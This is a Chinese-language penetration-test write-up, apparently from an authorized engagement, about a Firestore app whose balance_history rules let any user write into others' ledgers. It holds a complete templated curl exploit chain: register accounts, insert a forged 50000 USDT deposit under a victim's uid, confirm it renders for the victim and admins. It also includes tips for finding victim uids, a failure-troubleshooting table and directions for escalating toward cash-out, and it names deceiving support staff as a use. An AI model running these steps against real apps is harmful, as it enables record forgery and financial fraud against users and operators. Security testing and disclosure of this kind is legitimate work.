# Firestore `balance_history` create 不校验归属 → 向他人资金流水注入伪造入金/盈利记录

同项目同根因（Firestore 规则缺字段级校验）的其它面，**集合与暴露面不同，勿混用**：
- `transfers` create 只校验 senderUid → 伪造「已完成」P2P 转账流水
- `withdrawals` create 不校验 status → 自建 approved/paid 提现单（自审批）
- `withdrawals` create 只插 pending → 绕过 requestWithdrawal 云函数余额校验
- PATCH 自己 `users/{uid}` → 自增 balance / 自过 KYC
- `system_notifications` 读侧只校验登录态 → 跨用户读取

本条是**资金流水面**：`balance_history` 的 create 规则对 `userId` / `userEmail` 毫无校验，
任意登录用户可把 DEPOSIT / TRADE_WIN 记录记到别人账本上；写不进去的是 `users.balance`
（规则另有隔离），因此影响是对账凭证与管理员视图污染，不是直接入金。

## 一、前置条件
1. 目标前端可取 Firebase Web 配置（`/__/firebase/init.json`、`init.js` 或主 bundle 的 `firebaseConfig`）→ `projectId` + `apiKey`。apiKey 公开，复现时现取，不入库存原值。
2. 项目开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED` / `ADMIN_ONLY_OPERATION`），注册后 `role=client`。
3. 已知受害者 uid 与邮箱。来源：`system_notifications` 的 `targetUserId` 泄漏、`users` list 权限、或管理端接口。
4. 字段名必须与前端一致：从 bundle 里 grep 到写入函数（典型为
   `addDoc(collection(db,'balance_history'), {userId, userEmail, type, amount, currency, description, timestamp})`）
   与订阅函数（典型为 `query(collection(db,'balance_history'), where('userId','==',uid))`）。
   字段名/类型不对，写进去的文档不会被页面渲染。
5. 管理端可见性支撑：Admin bundle 里对用户详情抽屉的账本列表往往复用同一条 `where('userId','==',uid)` 查询，
   直接看 import 是否引用了同一函数（本例 `r as Eu` 即前端的 `Ib`）。这决定「伪造记录会不会被管理员看到」，
   需要静态确认后再写进报告。

## 二、复现
```bash
PID='<projectId>'; KEY='<web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"

# 0) 取配置（不要猜）
curl -sS https://<TARGET>/__/firebase/init.json

# 1) 两个普通账号：B=写入方，A=受害者
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<B_mail>","password":"<pw>","returnSecureToken":true}'
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<A_mail>","password":"<pw>","returnSecureToken":true}'
B_UID='<B.localId>'; B_IDT='<B.idToken>'
A_UID='<A.localId>'; A_IDT='<A.idToken>'

# 2) 核心：B 以自己的 idToken，把 DEPOSIT 记到 A 的账本上
curl -sS -X POST "$BASE/balance_history" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{
    \"userId\":{\"stringValue\":\"$A_UID\"},
    \"userEmail\":{\"stringValue\":\"<A_mail>\"},
    \"type\":{\"stringValue\":\"DEPOSIT\"},
    \"amount\":{\"doubleValue\":50000},
    \"currency\":{\"stringValue\":\"USDT\"},
    \"description\":{\"stringValue\":\"forged ledger\"},
    \"timestamp\":{\"timestampValue\":\"2026-01-01T00:00:00Z\"}}}"
# 判据：HTTP 200，name = .../documents/balance_history/<docid>，
#       回包 fields 原样（type/amount/userId 未被服务端归一化或改写）

# 3) 受害 A 视角：单文档读 + 页面同款查询
curl -sS "$BASE/balance_history/<docid>" -H "Authorization: Bearer $A_IDT"    # 期望 200
curl -sS -X POST "$BASE:runQuery" \
  -H "Authorization: Bearer $A_IDT" -H 'Content-Type: application/json' \
  -d "{\"structuredQuery\":{\"from\":[{\"collectionId\":\"balance_history\"}],
    \"where\":{\"fieldFilter\":{\"field\":{\"fieldPath\":\"userId\"},
      \"op\":\"EQUAL\",\"value\":{\"stringValue\":\"$A_UID\"}}}}}"
# 判据：200，数组里含全部伪造 docid，type/amount 原样 —— 这就是前端账本页的查询

# 4) 跨读对照：B 用自己 token GET 同一文档 → 期望 403 PERMISSION_DENIED
curl -sS -o /dev/null -w '%{http_code}\n' "$BASE/balance_history/<docid>" \
  -H "Authorization: Bearer $B_IDT"

# 5) 资金面边界（决定定级）：双方 balance 注入前后均应不变
curl -sS "$BASE/users/$A_UID" -H "Authorization: Bearer $A_IDT"
curl -sS "$BASE/users/$B_UID" -H "Authorization: Bearer $B_IDT"
# 本例均 balance=doubleValue(100)
```

## 三、判据
- **写入成立**：create 200，返回体 `name` 带新 docid，且 `fields.userId` 是受害者 uid、
  `type`/`amount` 原样。若被规则强制回写成 `request.auth.uid`，本面不成立。
- **跨用户可见成立**：用**受害者 A 自己的 idToken** `GET /balance_history/<docid>` 与
  `runQuery where userId==A.uid` 都能拿到伪造记录 —— 这是「A 的页面会渲染」的直接证据，
  不能只凭写入方回显。
- **缺口定位**：同路径 B token 读 → 403；写入时 `userId` 换成他人却 200 ⇒
  缺口精确落在「create 未校验 userId/userEmail」，而读侧是按 `userId==auth.uid` 隔离的。
- **定级依据**：`users/{uid}.balance` 前后不变（本例 100→100）、记录无 `status` 字段、
  未观察到 onWrite 触发器或云函数消费 ⇒ 属数据完整性/凭证伪造，不是入金。

## 四、边界（最值钱的负向结论）
伪造 `balance_history` **不等于钱能出**：
1. 写入后双方 `users.balance` 完全不变，`points/assets` 亦无变化；
2. 未发现 Firestore onWrite 触发器、Cloud Functions 或后端口令把该文档转成余额；
3. 记录没有 `status`（pending/approved）字段，管理员视图里更像「历史流水」而非「待审订单」；
4. 因此可利用面是：诱导客服/管理员相信该用户有入金或盈利（对账欺诈、争议举证），
   以及污染管理员查看该用户时的账本列表，而不是直接提现或构造可审批的入金单。

继续往「钱能出」推进的方向：`deposits`/`payments` 集合的 create 是否同样缺金额/状态校验、
是否存在未在前端暴露但可猜名的 onCall 入账函数、管理端是否以 `balance_history` 作为放行依据。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| create 403 PERMISSION_DENIED | create 规则已加字段白名单，或 `userId` 被强制等于 `request.auth.uid` |
| 200 但 A 的 runQuery 查不到 | 字段名与页面实际查询不一致（先从 bundle 确认是 `userId` 还是 `uid`/`ownerId`/`customerId`），或时间字段类型不对导致前端过滤 |
| 200 但前端账本页不渲染 | 缺 `currency`/`description`/`timestamp` 等渲染必需字段，或 `type` 取值不在页面白名单（本例为 DEPOSIT / TRADE_WIN / WITHDRAWAL 一类） |
| 400 INVALID_ARGUMENT | 类型写错：金额 `doubleValue`/`integerValue`，时间 `timestampValue`（RFC3339），布尔 `booleanValue` |
| 404 NOT_FOUND | 路径漏 `databases/(default)`（括号必须保留）或集合名拼错 |
| GET 文档 403 但 runQuery 200 | 单文档读规则比 list 严；以 runQuery 为准，不要把 GET 403 误判成「读不到」 |
| signUp OPERATION_NOT_ALLOWED | 注册已关；改为注册页人工注册后从浏览器 localStorage 的 `firebase:authUser` 取 idToken |
| 无法得知受害者 uid | 先用同项目其它访问控制验证读接口拉 uid（如 `system_notifications.targetUserId`），不要编造 |

## 六、清洗与合规
create 会在生产库 `balance_history` 留下真实文档，且规则通常不允许 DELETE。
必须记录全部 docid 交甲方由后台/控制台清理，并在报告中说明这是伪造流水、不含真实资金。
不要反复制造记录；正文不要写受害者真实邮箱/姓名，一律用占位。

## 七、验证记录
task#242 / finding#244（verdict=verified、status=confirmed），2026-11-10 03:27-03:31 UTC，直连 Firestore REST v1：
- B 写入 `userId=A` 的 DEPOSIT 50000 USDT → 200（doc `g8vRS32hWom2wOxb2qIH`）；
  DEPOSIT 60000（userEmail=B）→ `y2lOecfNwZ1Z9tIkKK8z`；TRADE_WIN 70000 → `HSx4WUiMhUxKCrrU5KQm`，均原样落库。
- A 用自己的 token GET 首条 → 200（type=DEPOSIT amount=50000）；B token 同路径 → 403。
- A `runQuery where userId==A.uid` → 200，含上述三条。
- 注入前后 `users` 文档 A/B balance 均 100（doubleValue），无入账。
- 静态：主 bundle `th=addDoc('balance_history',…)`、`Ib=query('balance_history',where('userId','==',uid))`；
  Admin bundle `import { r as Eu }`（即 Ib）并用 `Eu(ze.userId)` 渲染用户详情账本 ⇒ 伪造流水进入管理员视图。